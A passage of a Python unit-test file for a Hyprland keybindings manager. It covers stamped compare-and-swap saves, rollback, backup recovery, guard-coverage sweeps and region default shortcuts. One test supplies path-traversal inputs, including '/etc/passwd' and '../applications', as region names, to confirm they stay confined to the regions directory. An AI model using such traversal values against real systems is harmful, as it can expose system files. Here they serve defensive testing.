                expected_stamp=keybinds_manager.compute_file_stamp(self.path))
        self.assertFalse(res["success"], res)
        self.assertIn("previous file was restored", res["error"])
        self.assertEqual(calls["n"], 2, "the rollback must have been attempted")
        self.assertEqual(self._read(self.path), original)
        self.assertEqual(self._read(self.backup), backup)
        self.assertEqual(self.reload_calls, [])

    def test_rollback_reports_stale_when_an_external_write_wins(self):
        # The rollback restores the pre-attempt snapshot; it must not bypass the
        # CAS and overwrite bytes another writer saved in the meantime.
        original = 'o.bind("SUPER + A", "A", "a")\n'
        backup = 'o.bind("SUPER + OLD", "Old", "old")\n'
        external = original + 'o.bind("SUPER + B", "External", "b")\n'
        self._write(self.path, original)
        self._write(self.backup, backup)
        real_atomic = keybinds_manager._atomic_write_bindings_file
        calls = {"n": 0}

        def _external_then_fail(path, content, target_dir, exists, **kwargs):
            calls["n"] += 1
            if calls["n"] == 1:
                # The recovery attempt fails after a non-cooperating writer has
                # replaced the file. The rollback must see the new stamp.
                self._write(path, external)
                raise OSError("simulated write failure")
            return real_atomic(path, content, target_dir, exists, **kwargs)

        with mock.patch.object(keybinds_manager, "_atomic_write_bindings_file",
                               side_effect=_external_then_fail):
            res = keybinds_manager.recover_from_backup(
                expected_stamp=keybinds_manager.compute_file_stamp(self.path))
        self.assertFalse(res["success"], res)
        self.assertTrue(res["stale"], res)
        self.assertEqual(res["stamp"]["sha256"],
                         keybinds_manager.compute_file_stamp(self.path)["sha256"])
        self.assertEqual(self._read(self.path), external,
                         "the rollback overwrote the external writer's bytes")
        self.assertEqual(self._read(self.backup), backup)
        self.assertEqual(self.reload_calls, [])

    def test_recovery_refuses_a_backup_that_does_not_compile(self):
        original = 'o.bind("SUPER + A", "A", "a")\n'
        self._write(self.path, original)
        self._write(self.backup, "this is not lua (\n")
        res = keybinds_manager.recover_from_backup(
            expected_stamp=keybinds_manager.compute_file_stamp(self.path))
        self.assertFalse(res["success"], res)
        self.assertIn("refusing to recover", res["error"])
        self.assertEqual(self._read(self.path), original)
        self.assertEqual(self._read(self.backup), "this is not lua (\n")

    def test_recovery_is_stamped_and_refuses_an_old_snapshot(self):
        original = 'o.bind("SUPER + A", "A", "a")\n'
        self._write(self.path, original)
        self._write(self.backup, 'o.bind("SUPER + OLD", "Old", "old")\n')
        stale = keybinds_manager.compute_file_stamp(self.path)
        self._write(self.path, original + 'o.bind("SUPER + B", "B", "b")\n')
        res = keybinds_manager.recover_from_backup(expected_stamp=stale)
        self.assertFalse(res["success"], res)
        self.assertTrue(res["stale"], res)
        self.assertIn("SUPER + B", self._read(self.path))
        self.assertEqual(self._read(self.backup),
                         'o.bind("SUPER + OLD", "Old", "old")\n')

    # -- (c) a refused final check must not displace the prior backup -------

    def test_refused_final_stale_check_keeps_the_previous_backup(self):
        original = 'o.bind("SUPER + A", "A", "a")\n'
        external = (original + 'o.bind("SUPER + B", "External", "b")\n')
        previous_backup = "-- PREVIOUS KNOWN-GOOD BACKUP\n"
        self._write(self.path, original)
        self._write(self.backup, previous_backup)
        stamp = keybinds_manager.compute_file_stamp(self.path)
        real_atomic = keybinds_manager._atomic_write_bindings_file

        def _external_write_before_commit(path, content, target_dir, exists,
                                          **kwargs):
            # The outer final CAS already passed; a non-cooperating writer lands
            # in the remaining window, so the atomic writer's own check refuses.
            self._write(path, external)
            return real_atomic(path, content, target_dir, exists, **kwargs)

        with mock.patch.object(keybinds_manager, "_atomic_write_bindings_file",
                               side_effect=_external_write_before_commit):
            res = keybinds_manager.set_keybinding(
                "SUPER + C", "Mine", "mine", expected_stamp=stamp)
        self.assertFalse(res["success"], res)
        self.assertTrue(res["stale"], res)
        self.assertEqual(self._read(self.path), external)
        self.assertEqual(self._read(self.backup), previous_backup,
                         "a refused save displaced the previous recovery backup")
        self.assertEqual(self.reload_calls, [])

    # -- (b) the conflict dialog is re-armed when the stamp moves ----------

    def test_panel_reloads_conflicts_and_rearms_on_stamp_refresh(self):
        panel = (pathlib.Path(__file__).parent.parent
                 / "KeybindsPanel.qml").read_text(encoding="utf-8")
        stale_start = panel.index("if (parsed.stale === true)")
        stale_end = panel.index("if (parsed.occupied === true)", stale_start)
        stale = panel[stale_start:stale_end]
        # The stamp update, confirmation invalidation and conflict-model reload
        # happen in the same branch...
        self.assertIn("root.modelData.bindings_stamp = parsed.stamp", stale)
        self.assertIn("root.invalidateConflictConfirmation()", stale)
        self.assertIn("root.loadData()", stale)
        # ...and the old answer is never replayed: the re-check uses the plain
        # set verb, so a fresh conflict dialog (and a second confirm) is needed.
        self.assertIn("root.rebasePendingWrite", stale)
        self.assertIn("root.startWorker(setProc", stale)
        self.assertNotIn("overrideProc", stale)
        self.assertIn("root.staleRebaseTried = true", stale)

        resend_start = panel.index("function resendWithConsent()")
        resend_end = panel.index("function occupiedMessage", resend_start)
        resend = panel[resend_start:resend_end]
        self.assertIn("stampKey(root.pendingWriteStamp)", resend)
        self.assertIn("invalidateConflictConfirmation()", resend)
        self.assertIn("root.startWorker(setProc", resend)
        self.assertIn("root.startWorker(overrideProc", resend)

        occupied_start = panel.index("if (parsed.occupied === true)")
        occupied_end = panel.index("if (parsed.success === false)", occupied_start)
        occupied = panel[occupied_start:occupied_end]
        self.assertIn("root.staleRebaseTried = false", occupied,
                      "a fresh conflict must re-arm the one-rebase guard")

    def test_recover_is_a_dedicated_stamped_cli_verb(self):
        self._write(self.path, 'o.bind("SUPER + A", "A", "a")\n')
        self._write(self.backup, 'o.bind("SUPER + OLD", "Old", "old")\n')
        # No stamp: refused exactly like every other config write.
        out = io.StringIO()
        with mock.patch.object(sys, "argv", ["keybinds_manager.py", "recover"]), \
                mock.patch.object(sys, "stdin",
                                  io.StringIO(json.dumps({}) + "\n")), \
                mock.patch.object(sys, "stdout", out):
            with self.assertRaises(SystemExit) as caught:
                keybinds_manager.main()
        self.assertEqual(caught.exception.code, 1)
        self.assertIn("expected_stamp is required", out.getvalue())
        self.assertEqual(self._read(self.path),
                         'o.bind("SUPER + A", "A", "a")\n')

        out = io.StringIO()
        payload = {"expected_stamp": keybinds_manager.compute_file_stamp(self.path)}
        with mock.patch.object(sys, "argv", ["keybinds_manager.py", "recover"]), \
                mock.patch.object(sys, "stdin",
                                  io.StringIO(json.dumps(payload) + "\n")), \
                mock.patch.object(sys, "stdout", out):
            keybinds_manager.main()
        self.assertTrue(json.loads(out.getvalue())["success"], out.getvalue())
        self.assertEqual(self._read(self.path),
                         'o.bind("SUPER + OLD", "Old", "old")\n')


def _naive_non_atomic_write(path, content, target_dir, exists, writer_lock=None,
                            expected_stamp=None, proposed=None):
    """The old direct write, used only by the guard-deletion sweep."""
    with open(path, "w", encoding="utf-8") as f:
        half = len(content) // 2
        f.write(content[:half])
        f.flush()
        time.sleep(0.25)
        f.write(content[half:])


def _noop_lock(path):
    return contextlib.nullcontext()


class TestHancoreGuardDeletionSweep(unittest.TestCase):
    """Delete each guard, run the exact test that names it, and assert it fails.

    The control run proves the test passes with the guard present; the patched
    run must fail, otherwise the guard is not actually covered.
    """

    def _run_named(self, name):
        result = unittest.TestResult()
        unittest.TestSuite([TestHancoreSnapshotAndConsent(name)]).run(result)
        return result

    def _assert_guard_is_required(self, name, patcher):
        control = self._run_named(name)
        if control.skipped:
            # A harness condition (no trusted compiler, etc.) is not evidence
            # that the guard works; skip the sweep loudly instead of passing.
            self.skipTest("harness skipped %s: %s"
                          % (name, control.skipped[0][1]))
        self.assertEqual([], control.failures + control.errors,
                         f"{name} should pass with its guard in place")
        with patcher:
            broken = self._run_named(name)
        if broken.skipped and not (broken.failures or broken.errors):
            self.skipTest("harness skipped the guard-removal run of %s: %s"
                          % (name, broken.skipped[0][1]))
        self.assertTrue(broken.failures or broken.errors,
                        f"deleting the guard did not make {name} fail")

    def test_stale_check_guard_is_covered(self):
        self._assert_guard_is_required(
            "test_external_change_after_load_is_rejected_as_stale",
            mock.patch.object(keybinds_manager, "_stamp_matches",
                              return_value=True))

    def test_writer_lock_guard_is_covered(self):
        self._assert_guard_is_required(
            "test_concurrent_writes_are_serialised_by_the_lock",
            mock.patch.object(keybinds_manager, "_exclusive_file_lock",
                              new=_noop_lock))

    def test_atomic_write_guard_is_covered(self):
        self._assert_guard_is_required(
            "test_atomic_write_never_exposes_a_partial_file",
            mock.patch.object(keybinds_manager, "_atomic_write_bindings_file",
                              new=_naive_non_atomic_write))

    def test_override_consent_guard_is_covered(self):
        self._assert_guard_is_required(
            "test_occupied_shortcut_needs_explicit_consent",
            mock.patch.object(keybinds_manager, "_override_consent",
                              return_value=True))


class TestRegionDefaults(unittest.TestCase):
    """Region default bindings (regions/<region>.lua) must be parsed and enforced.

    Issue #27: ChatGPT, YouTube, X and the other region shortcuts live in a
    subdirectory the old top-level walk skipped, so the panel never listed them,
    never warned about a colliding chord and never emitted the hl.unbind that
    keeps two apps from firing on one keypress.
    """

    GLOBAL_LUA = ('-- region defaults\n'
                  'o.bind("SUPER + SHIFT + A", "ChatGPT", { webapp = "https://chatgpt.com" })\n'
                  'o.bind("SUPER + SHIFT + Y", "YouTube", { webapp = "https://youtube.com/" })\n')
    CN_LUA = ('o.bind("SUPER + SHIFT + A", "DeepSeek", '
              '{ webapp = "https://chat.deepseek.com/" })\n')

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.dir = self._tmp.name
        self.defaults = os.path.join(self.dir, "defaults")
        os.makedirs(os.path.join(self.defaults, "regions"))
        with open(os.path.join(self.defaults, "applications.lua"), "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + RETURN", "Terminal", o.launch_terminal())\n')
        self._write_region("global", self.GLOBAL_LUA)
        self._write_region("cn", self.CN_LUA)
        self.region_file = os.path.join(self.dir, "region")
        self._saved = (keybinds_manager.DEFAULT_BINDINGS_DIR,
                       keybinds_manager.REGION_FILE_PATH,
                       keybinds_manager.USER_BINDINGS_PATH,
                       keybinds_manager.reload_hyprland,
                       keybinds_manager.subprocess.run,
                       os.environ.get("OMARCHY_REGION_FILE"))
        keybinds_manager.DEFAULT_BINDINGS_DIR = self.defaults
        keybinds_manager.REGION_FILE_PATH = self.region_file
        keybinds_manager.reload_hyprland = lambda: {
            "success": True, "reload_output": "", "config_errors": ""}
        keybinds_manager.subprocess.run = lambda *a, **k: types.SimpleNamespace(
            returncode=0, stdout="", stderr="")
        os.environ.pop("OMARCHY_REGION_FILE", None)
        self.home = os.path.join(self.dir, "home")
        os.makedirs(os.path.join(self.home, ".config", "hypr"), exist_ok=True)
        self.path = os.path.join(self.home, ".config", "hypr", "bindings.lua")
        keybinds_manager.USER_BINDINGS_PATH = self.path

    def tearDown(self):
        (keybinds_manager.DEFAULT_BINDINGS_DIR,
         keybinds_manager.REGION_FILE_PATH,
         keybinds_manager.USER_BINDINGS_PATH,
         keybinds_manager.reload_hyprland,
         keybinds_manager.subprocess.run,
         saved_env) = self._saved
        if saved_env is None:
            os.environ.pop("OMARCHY_REGION_FILE", None)
        else:
            os.environ["OMARCHY_REGION_FILE"] = saved_env
        self._tmp.cleanup()

    def _write_region(self, name, text):
        with open(os.path.join(self.defaults, "regions", name + ".lua"), "w",
                  encoding="utf-8") as f:
            f.write(text)

    def _set_region(self, text):
        with open(self.region_file, "w", encoding="utf-8") as f:
            f.write(text)

    def _rows(self):
        return keybinds_manager.parse_default_bindings()

    def test_global_region_bindings_are_parsed_without_a_region_file(self):
        rows = self._rows()
        chatgpt = [r for r in rows if r["description"] == "ChatGPT"]
        self.assertEqual(1, len(chatgpt), rows)
        row = chatgpt[0]
        self.assertEqual("SUPER + SHIFT + A", row["key"])
        self.assertEqual("default", row["source"])
        self.assertEqual("Applications", row["category"])
        self.assertEqual("regions/global.lua", row["file"])
        self.assertEqual('{ webapp = "https://chatgpt.com" }', row["action"])
        # The top-level files are still parsed.
        self.assertTrue(any(r["key"] == "SUPER + RETURN" for r in rows))

    def test_the_region_file_picks_exactly_one_region(self):
        self._set_region("cn\n")
        rows = self._rows()
        descs = {r["description"] for r in rows}
        self.assertIn("DeepSeek", descs)
        self.assertNotIn("ChatGPT", descs)       # global must not leak in
        self.assertNotIn("YouTube", descs)
        cn = [r for r in rows if r["description"] == "DeepSeek"][0]
        self.assertEqual("regions/cn.lua", cn["file"])
        self.assertEqual("Applications", cn["category"])

    def test_region_env_var_wins_like_o_region(self):
        self._set_region("global\n")
        override = os.path.join(self.dir, "custom-region")
        with open(override, "w", encoding="utf-8") as f:
            f.write("cn")
        os.environ["OMARCHY_REGION_FILE"] = override
        descs = {r["description"] for r in self._rows()}
        self.assertIn("DeepSeek", descs)
        self.assertNotIn("ChatGPT", descs)

    def test_a_blank_region_file_means_global(self):
        self._set_region("\n")
        descs = {r["description"] for r in self._rows()}
        self.assertIn("ChatGPT", descs)

    def test_the_region_line_is_not_stripped_like_o_region(self):
        # o.region() returns the raw first line, so anything a module name cannot
        # hold — padding, a CR from CRLF, an embedded space — selects nothing.
        for raw in ("   \n", " cn\n", "cn \n", "cn\r\n", "c n\n"):
            with self.subTest(raw=raw):
                self._set_region(raw)
                self.assertEqual("", keybinds_manager._active_region(), repr(raw))
                descs = {r["description"] for r in self._rows()}
                self.assertNotIn("ChatGPT", descs)
                self.assertNotIn("DeepSeek", descs)
        # A final line without a newline is still the whole line.
        self._set_region("cn")
        self.assertEqual("cn", keybinds_manager._active_region())
        self.assertIn("DeepSeek", {r["description"] for r in self._rows()})

    def test_a_long_region_file_keeps_its_first_line(self):
        # Only the first line chooses the region: a comment or padding after it
        # must not push the file past a cap and flip the choice back to global.
        self._set_region("cn\n" + "#" * 4096 + "\n")
        self.assertEqual("cn", keybinds_manager._active_region())
        self.assertIn("DeepSeek", {r["description"] for r in self._rows()})
        # A first line that cannot be a region name selects nothing.
        self._set_region("x" * 300 + "\n")
        self.assertEqual("", keybinds_manager._active_region())
        descs = {r["description"] for r in self._rows()}
        self.assertNotIn("ChatGPT", descs)
        self.assertNotIn("DeepSeek", descs)

    def test_removed_preinstalls_marker_skips_the_region_defaults(self):
        # applications.lua requires the region module only inside
        # o.preinstalled_bindings_enabled(); the marker switches that off.
        marker = os.path.join(self.dir, "preinstalls-removed")
        with open(marker, "w", encoding="utf-8") as f:
            f.write("")
        saved = keybinds_manager.PREINSTALLS_REMOVED_MARKER
        keybinds_manager.PREINSTALLS_REMOVED_MARKER = marker
        try:
            descs = {r["description"] for r in self._rows()}
            self.assertNotIn("ChatGPT", descs)
            self.assertNotIn("DeepSeek", descs)
            self.assertIn("Terminal", descs)
        finally:
            keybinds_manager.PREINSTALLS_REMOVED_MARKER = saved
        self.assertIn("ChatGPT", {r["description"] for r in self._rows()})

    def test_an_unknown_region_loads_no_region_file(self):
        # require_optional skips a region module that does not exist: Hyprland
        # loads nothing, so the panel must not fall back to global either.
        self._set_region("eu\n")
        descs = {r["description"] for r in self._rows()}
        self.assertNotIn("ChatGPT", descs)
        self.assertNotIn("DeepSeek", descs)
        self.assertTrue(any(d == "Terminal" for d in descs))

    def test_a_region_name_cannot_escape_the_regions_directory(self):
        for bogus in ("../applications", "..%2Fapplications", "/etc/passwd",
                      "global/../../applications", "global.lua"):
            with self.subTest(bogus=bogus):
                self._set_region(bogus + "\n")
                rows = self._rows()
                descs = {r["description"] for r in rows}
                self.assertNotIn("ChatGPT", descs)
                self.assertNotIn("DeepSeek", descs)
                # "../applications" would have re-parsed the top-level file.
                self.assertEqual(
                    1, sum(1 for r in rows if r["description"] == "Terminal"))

    def test_region_pathology_is_skipped_like_any_other_default_file(self):
        # An oversized or non-regular region file is refused by the bounded
        # reader instead of blocking or flooding the model.
        with open(os.path.join(self.defaults, "regions", "global.lua"), "wb") as f:
            f.write(b'-- ' + b"x" * (keybinds_manager.MAX_FILE_BYTES + 16) + b"\n"
                    + self.GLOBAL_LUA.encode())
        descs = {r["description"] for r in self._rows()}
        self.assertNotIn("ChatGPT", descs)
        os.remove(os.path.join(self.defaults, "regions", "global.lua"))
        os.mkdir(os.path.join(self.defaults, "regions", "global.lua"))
        descs = {r["description"] for r in self._rows()}
        self.assertNotIn("ChatGPT", descs)

    def test_user_bind_on_a_region_chord_needs_consent_and_emits_the_unbind(self):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write("")
        # Without consent the colliding chord is refused and ChatGPT is named.
        refused = keybinds_manager.set_keybinding(
            "SUPER + SHIFT + A", "Antigravity", "omarchy-agent --agent agy", "")
        self.assertFalse(refused["success"])
        self.assertTrue(refused.get("occupied"))
        self.assertEqual(["ChatGPT"],
                         [b["description"] for b in refused.get("occupied_by", [])])
        with open(self.path, encoding="utf-8") as f:
            self.assertEqual("", f.read())
        # With consent the save shadows the shipped region bind explicitly, so
        # only the user's app fires on the next keypress.
        res = keybinds_manager.set_keybinding(
            "SUPER + SHIFT + A", "Antigravity", "omarchy-agent --agent agy", "",
            confirm_override=True)
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertIn('hl.unbind("SUPER + SHIFT + A")', content)
        self.assertIn('o.bind("SUPER + SHIFT + A", "Antigravity"', content)

    def test_region_chords_are_part_of_the_conflict_graph(self):
        # With an unbind the region default is switched off and tidy; without
        # one it is still live in Hyprland, so it shares the chord's conflict.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('hl.unbind("SUPER + SHIFT + A")\n'
                    'o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n')
        model = keybinds_manager.build_complete_model()
        rows = {r["description"]: r for r in model["active"]
                if r["key"] == "SUPER + SHIFT + A"}
        self.assertIn("Antigravity", rows)
        self.assertIn("ChatGPT", rows)
        self.assertEqual("disabled", rows["ChatGPT"]["status"])
        self.assertEqual([], model["conflicts"])

        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n'
                    'o.bind("SUPER + SHIFT + A", "Other", "b")\n')
        model = keybinds_manager.build_complete_model()
        conflicts = {c["key"]: sorted(b["description"] for b in c["bindings"])
                     for c in model["conflicts"]}
        self.assertEqual(["Antigravity", "ChatGPT", "Other"],
                         conflicts.get("SUPER + SHIFT + A"))

    def test_a_lone_user_bind_without_unbind_conflicts_with_the_region_default(self):
        # Pre-upgrade file: a custom binding on a region chord and no hl.unbind.
        # Hyprland fires the shipped ChatGPT binding too, so the model must keep
        # it live and report the collision instead of marking it disabled.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n')
        model = keybinds_manager.build_complete_model()
        rows = {r["description"]: r for r in model["active"]
                if r["key"] == "SUPER + SHIFT + A"}
        self.assertEqual("default", rows["ChatGPT"]["status"])
        self.assertEqual("custom", rows["Antigravity"]["status"])
        conflicts = {c["key"]: sorted(b["description"] for b in c["bindings"])
                     for c in model["conflicts"]}
        self.assertEqual(["Antigravity", "ChatGPT"],
                         conflicts.get("SUPER + SHIFT + A"))

    def test_editing_a_custom_row_on_a_region_chord_needs_override_consent(self):
        # In-place rename of an existing custom row used to skip the occupied
        # check and silently write hl.unbind for the region default.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n')
        refused = keybinds_manager.set_keybinding(
            "SUPER + SHIFT + A", "Antigravity renamed", "agy", "",
            old_key="SUPER + SHIFT + A", old_description="Antigravity",
            old_command="agy")
        self.assertFalse(refused["success"], refused)
        self.assertTrue(refused.get("occupied"))
        self.assertEqual(["ChatGPT"],
                         [e["description"] for e in refused.get("occupied_by", [])])
        with open(self.path, encoding="utf-8") as f:
            self.assertEqual('o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n',
                             f.read())
        res = keybinds_manager.set_keybinding(
            "SUPER + SHIFT + A", "Antigravity renamed", "agy", "",
            old_key="SUPER + SHIFT + A", old_description="Antigravity",
            old_command="agy", confirm_override=True)
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertIn('hl.unbind("SUPER + SHIFT + A")', content)
        self.assertIn('"Antigravity renamed"', content)
        self.assertNotIn('"Antigravity"', content)

    def test_editing_an_already_overridden_region_row_needs_no_second_consent(self):
        # The file already unbound the region default; renaming the user's own
        # row changes nothing about that, so no override prompt is raised.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('hl.unbind("SUPER + SHIFT + A")\n'
                    'o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n')
        res = keybinds_manager.set_keybinding(
            "SUPER + SHIFT + A", "Antigravity renamed", "agy", "",
            old_key="SUPER + SHIFT + A", old_description="Antigravity",
            old_command="agy")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertEqual(1, content.count('hl.unbind("SUPER + SHIFT + A")'))
        self.assertIn('"Antigravity renamed"', content)

    def test_moving_a_custom_row_off_a_region_chord_keeps_the_default_active(self):
        # Moving a custom binding away from a chord it shared with an active
        # regional default must not emit hl.unbind for the old chord: that
        # disabled the unrelated stock ChatGPT shortcut.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n')
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Z", "Antigravity", "agy", "",
            old_key="SUPER + SHIFT + A", old_description="Antigravity",
            old_command="agy")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertNotIn('hl.unbind("SUPER + SHIFT + A")', content)
        self.assertNotIn('o.bind("SUPER + SHIFT + A"', content)
        self.assertIn('o.bind("SUPER + ALT + Z", "Antigravity"', content)
        rows = {r["description"]: r for r in keybinds_manager.build_complete_model()["active"]
                if r["key"] == "SUPER + SHIFT + A"}
        self.assertIn("ChatGPT", rows)
        self.assertEqual("default", rows["ChatGPT"]["status"])

    def test_moving_one_of_two_custom_rows_off_a_region_chord_keeps_the_default_active(self):
        # Moving one of two additive custom bindings off the old chord must not
        # emit hl.unbind there: an active regional default it shared stays live
        # beside the remaining custom row.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n'
                    'o.bind("SUPER + SHIFT + A", "Other", "other")\n')
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Z", "Antigravity", "agy", "",
            old_key="SUPER + SHIFT + A", old_description="Antigravity",
            old_command="agy")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertNotIn('hl.unbind("SUPER + SHIFT + A")', content)
        self.assertNotIn('o.bind("SUPER + SHIFT + A", "Antigravity"', content)
        self.assertIn('o.bind("SUPER + SHIFT + A", "Other", "other")', content)
        self.assertIn('o.bind("SUPER + ALT + Z", "Antigravity"', content)
        rows = {r["description"]: r for r in keybinds_manager.build_complete_model()["active"]
                if r["key"] == "SUPER + SHIFT + A"}
        self.assertIn("ChatGPT", rows)
        self.assertEqual("default", rows["ChatGPT"]["status"])
        self.assertEqual("custom", rows["Other"]["status"])

    def test_moving_a_custom_row_preserves_an_existing_unbind_on_the_old_chord(self):
        # The old chord already shadowed its region default. Moving one row off
        # must keep that unbind in place, keep the remaining row live, and not
        # add a second copy.
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('hl.unbind("SUPER + SHIFT + A")\n'
                    'o.bind("SUPER + SHIFT + A", "Antigravity", "agy")\n'
                    'o.bind("SUPER + SHIFT + A", "Other", "other")\n')
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Z", "Antigravity", "agy", "",
            old_key="SUPER + SHIFT + A", old_description="Antigravity",
            old_command="agy")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertEqual(1, content.count('hl.unbind("SUPER + SHIFT + A")'))
        self.assertNotIn('o.bind("SUPER + SHIFT + A", "Antigravity"', content)
        self.assertIn('o.bind("SUPER + SHIFT + A", "Other", "other")', content)
        self.assertIn('o.bind("SUPER + ALT + Z", "Antigravity"', content)
        rows = {r["description"]: r for r in keybinds_manager.build_complete_model()["active"]
                if r["key"] == "SUPER + SHIFT + A"}
        self.assertIn("ChatGPT", rows)
        self.assertEqual("disabled", rows["ChatGPT"]["status"])
        self.assertEqual("custom", rows["Other"]["status"])

    def test_moving_one_default_off_a_two_default_chord_keeps_the_sibling_active(self):
        # Moving one shipped default off a chord carrying two defaults must not
        # leave the unedited sibling dead: the chord unbind is followed by a
        # user bind restoring that sibling, and the model reports it active.
        self._write_region("global", self.GLOBAL_LUA
                           + 'o.bind("SUPER + SHIFT + A", "Cycle windows", '
                           'hl.dsp.window.cycle_next())\n')
        with open(self.path, "w", encoding="utf-8") as f:
            f.write("")
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Z", "Cycle windows", "",
            "hl.dsp.window.cycle_next()",
            old_key="SUPER + SHIFT + A", old_description="Cycle windows",
            old_action="hl.dsp.window.cycle_next()")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertEqual(1, content.count('hl.unbind("SUPER + SHIFT + A")'))
        self.assertIn('o.bind("SUPER + ALT + Z", "Cycle windows"', content)
        self.assertIn('o.bind("SUPER + SHIFT + A", "ChatGPT"', content)
        rows = {(r["key"], r["description"]): r
                for r in keybinds_manager.build_complete_model()["active"]}
        self.assertEqual("modified", rows[("SUPER + ALT + Z", "Cycle windows")]["status"])
        self.assertEqual("default", rows[("SUPER + SHIFT + A", "ChatGPT")]["status"])
        self.assertNotIn(("SUPER + SHIFT + A", "Cycle windows"), rows)

    def test_a_reemitted_sibling_row_is_not_mistaken_for_the_moved_default(self):
        # Written in either order after the chord unbind, a sibling row on the
        # old chord stays the shipped default while the moved row is recognised
        # at its new chord.
        self._write_region("global", self.GLOBAL_LUA
                           + 'o.bind("SUPER + SHIFT + A", "Cycle windows", '
                           'hl.dsp.window.cycle_next())\n')
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('hl.unbind("SUPER + SHIFT + A")\n'
                    'o.bind("SUPER + SHIFT + A", "ChatGPT", '
                    '{ webapp = "https://chatgpt.com" })\n'
                    'o.bind("SUPER + ALT + Z", "Cycle windows", '
                    'hl.dsp.window.cycle_next())\n')
        rows = {(r["key"], r["description"]): r
                for r in keybinds_manager.build_complete_model()["active"]}
        self.assertEqual("modified", rows[("SUPER + ALT + Z", "Cycle windows")]["status"])
        self.assertEqual("default", rows[("SUPER + SHIFT + A", "ChatGPT")]["status"])
        self.assertNotIn(("SUPER + SHIFT + A", "Cycle windows"), rows)

    def test_moving_a_default_does_not_duplicate_an_existing_variant_unbind(self):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write("hl['unbind']('SUPER + RETURN')\n")
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Q", "Terminal", "", "o.launch_terminal()",
            old_key="SUPER + RETURN", old_description="Terminal",
            old_action="o.launch_terminal()")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertEqual(1, content.count("SUPER + RETURN"))
        self.assertIn("hl['unbind']('SUPER + RETURN')", content)
        self.assertNotIn('hl.unbind("SUPER + RETURN")', content)

    def test_moving_a_default_does_not_duplicate_a_renamed_sibling_row(self):
        # A user row on the old chord with the sibling's action but a renamed
        # description already keeps that action alive; do not re-emit the
        # canonical sibling on top of it.
        self._write_region(
            "global",
            'o.bind("SUPER + SHIFT + A", "Next window", hl.dsp.window.cycle_next())\n'
            'o.bind("SUPER + SHIFT + A", "Prev window", hl.dsp.window.cycle_prev())\n')
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + SHIFT + A", "My prev", hl.dsp.window.cycle_prev())\n')
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Z", "Next window", "", "hl.dsp.window.cycle_next()",
            old_key="SUPER + SHIFT + A", old_description="Next window",
            old_action="hl.dsp.window.cycle_next()")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertEqual(1, content.count("hl.dsp.window.cycle_prev()"))
        self.assertIn('o.bind("SUPER + SHIFT + A", "My prev", hl.dsp.window.cycle_prev())', content)
        self.assertNotIn('"Prev window"', content)

    def test_moving_a_default_keeps_toggle_and_hold_siblings_verbatim(self):
        self._write_region(
            "global",
            'o.bind("SUPER + SHIFT + A", "Move me", hl.dsp.window.cycle_next())\n'
            'o.bind_toggle("SUPER + SHIFT + A", "Toggle thing", "mything")\n'
            'o.bind_hold("SUPER + SHIFT + A", "Hold start", "start-cmd", '
            '"Hold stop", "stop-cmd", { locked = true })\n')
        with open(self.path, "w", encoding="utf-8") as f:
            f.write("")
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Z", "Move me", "", "hl.dsp.window.cycle_next()",
            old_key="SUPER + SHIFT + A", old_description="Move me",
            old_action="hl.dsp.window.cycle_next()")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            content = f.read()
        self.assertIn('o.bind_toggle("SUPER + SHIFT + A", "Toggle thing", "mything")', content)
        self.assertNotIn('o.bind("SUPER + SHIFT + A", "Toggle thing"', content)
        self.assertIn('o.bind_hold("SUPER + SHIFT + A", "Hold start", "start-cmd"', content)
        self.assertIn('"stop-cmd"', content)

    def test_moving_a_default_refuses_a_toggle_sibling_it_cannot_reemit_safely(self):
        self._write_region(
            "global",
            'o.bind("SUPER + SHIFT + A", "Move me", hl.dsp.window.cycle_next())\n'
            'o.bind_toggle("SUPER + SHIFT + A", "Toggle odd", hl.dsp.bar.toggle())\n')
        with open(self.path, "w", encoding="utf-8") as f:
            f.write("")
        res = keybinds_manager.set_keybinding(
            "SUPER + ALT + Z", "Move me", "", "hl.dsp.window.cycle_next()",
            old_key="SUPER + SHIFT + A", old_description="Move me",
